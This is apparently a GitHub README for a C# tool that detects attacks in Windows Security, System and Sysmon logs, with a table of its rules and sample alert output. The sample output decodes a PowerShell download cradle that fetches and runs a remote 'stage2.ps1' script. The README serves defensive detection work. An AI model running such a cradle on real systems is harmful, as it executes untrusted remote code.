# Windows Threat Detector

[![CI](https://github.com/sourabhingale7/windows-threat-detector/actions/workflows/ci.yml/badge.svg)](https://github.com/sourabhingale7/windows-threat-detector/actions/workflows/ci.yml)
![.NET 8](https://img.shields.io/badge/.NET-8.0-512BD4)
![C#](https://img.shields.io/badge/C%23-12-239120)
![License](https://img.shields.io/badge/license-MIT-green)

A C# (.NET 8) detection engine that reads Windows Security, System and Sysmon events and raises **MITRE ATT&CK-mapped alerts** for the attacks SOC analysts see most on Windows hosts: brute-force logons that succeed, encoded PowerShell, malicious services, privileged group changes, LSASS credential dumping and log clearing.

It is a lightweight, testable take on what a SIEM analytics rule or an EDR detection does, useful for triaging a single host offline (incident response, lab work, or a machine without an agent).

## Detections

| ID | Detection | Events | Severity | MITRE ATT&CK |
|---|---|---|---|---|
| WTD-001 | Brute-force logons (sliding window), **Critical if followed by a successful logon** from the same source | 4625, 4624 | High / Critical | T1110.001 |
| WTD-002 | Security or System event log cleared | 1102, 104 | High | T1070.001 |
| WTD-003 | PowerShell with `-EncodedCommand` (all short forms); **the command is decoded** for the analyst | 4688, Sysmon 1 | High | T1059.001, T1027 |
| WTD-004 | New service that runs from a user-writable folder or through a script host | 7045 | High | T1543.003, T1569.002 |
| WTD-005 | Member added to a privileged group (Domain Admins, Administrators, ...) | 4728, 4732, 4756 | High / Critical | T1098 |
| WTD-006 | Process opens LSASS with memory-read access (Mimikatz, ProcDump, comsvcs), Defender excluded | Sysmon 10 | Critical | T1003.001 |

Each rule keeps false positives down on purpose: brute force is grouped per account **and** source, normal `-File` PowerShell is not flagged, signed services in Program Files are ignored, and Microsoft Defender's own LSASS access is allow-listed.

## Usage

```powershell
# 1. On the Windows host (as Administrator): export recent events, read-only
.\tools\Export-SecurityEvents.ps1 -Hours 24 -Path .\events.jsonl

# 2. Analyse (anywhere .NET 8 runs: Windows, Linux or macOS)
dotnet run --project src/ThreatDetector.Cli -- events.jsonl
dotnet run --project src/ThreatDetector.Cli -- events.jsonl --min-severity High
dotnet run --project src/ThreatDetector.Cli -- events.jsonl --json > alerts.json   # for a SIEM or SOAR
```

Exit codes: `0` no alerts, `1` usage or input error, `2` alerts found, so it can run in scheduled tasks and pipelines.

Try it with the included attack scenario (RDP brute force → encoded PowerShell download cradle → persistence service → Domain Admins change → LSASS dump → log cleared):

```bash
dotnet run --project src/ThreatDetector.Cli -- samples/attack-scenario.jsonl
```

```
Analysed 23 events with 6 rules: 6 alert(s)
==============================================================================
[CRITICAL] WTD-006 Possible credential dumping: LSASS memory access
  host: SRV-APP-02   time: 2026-12-07 09:12:40Z   MITRE: T1003.001
  pd64.exe opened lsass.exe with access 0x1fffff, which allows reading credentials from memory.
    sourceImage     C:\Users\Public\pd64.exe
    grantedAccess   0x1fffff

[CRITICAL] WTD-001 Brute force succeeded: failed logons followed by a successful logon
  host: SRV-APP-02   time: 2026-12-07 09:08:20Z   MITRE: T1110.001
  12 failed logons for 'administrator' from 203.0.113.77 within 10 minutes, then a successful logon.

[HIGH] WTD-003 PowerShell run with an encoded command
  host: SRV-APP-02   time: 2026-12-07 09:10:00Z   MITRE: T1059.001, T1027
    decodedCommand  IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.23/stage2.ps1')
...
```

The benign events in the same file (a normal `-File` PowerShell script, a signed service in Program Files, a single mistyped password, Microsoft Defender reading LSASS) raise no alerts. The test suite has 29 tests.

## Design

```
src/ThreatDetector/
  Models.cs            SecurityEvent, Alert, Severity
  EventReader.cs       JSON Lines reader; bad lines are reported, not silently dropped
  DetectionEngine.cs   IDetectionRule + engine (orders alerts by severity, then time)
  Rules/               one class per detection, each independently testable
src/ThreatDetector.Cli/  command-line front end (text or JSON output)
tests/ThreatDetector.Tests/  xUnit tests: positive and negative cases per rule + full scenario
tools/Export-SecurityEvents.ps1  exporter for Security, System and Sysmon logs
```

Adding a detection means writing one class that implements `IDetectionRule` and registering it in `DetectionEngine.CreateDefault()`.

## Quality gates (GitHub Actions)

- Build and test on **Ubuntu and Windows**, nullable reference types on, **warnings as errors**
- xUnit tests with code coverage, plus a run against the sample attack scenario
- `dotnet list package --vulnerable` for dependency CVEs
- **CodeQL** security-extended analysis for C#
- Every action pinned to a commit SHA

## Related

The same detections are available as Microsoft Sentinel KQL rules in [sentinel-detections](https://github.com/sourabhingale7/sentinel-detections), and the response steps are in [incident-response-toolkit](https://github.com/sourabhingale7/incident-response-toolkit).

## Author

Sourabh Ingale · C# / C++ developer turned Cloud Security Engineer · MSc Cyber Security (Oxford Brookes) · [LinkedIn](https://www.linkedin.com/in/soourabhingale7)
